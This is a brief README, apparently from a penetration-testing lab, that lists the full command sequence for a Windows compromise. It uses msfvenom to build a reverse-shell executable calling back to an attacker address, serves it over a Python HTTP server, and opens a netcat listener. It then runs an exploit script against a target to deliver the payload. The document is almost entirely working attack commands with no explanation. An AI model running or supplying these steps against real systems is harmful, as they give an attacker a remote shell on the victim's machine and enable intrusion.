## README

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.167 LPORT=80 -f exe -o letsgo.exe

python3 -m http.server 8080
nc -lvnp 443

python3 51010_v2.py --target 192.168.165.155 --file letsgo.exe --lhost 192.168.45.167
```
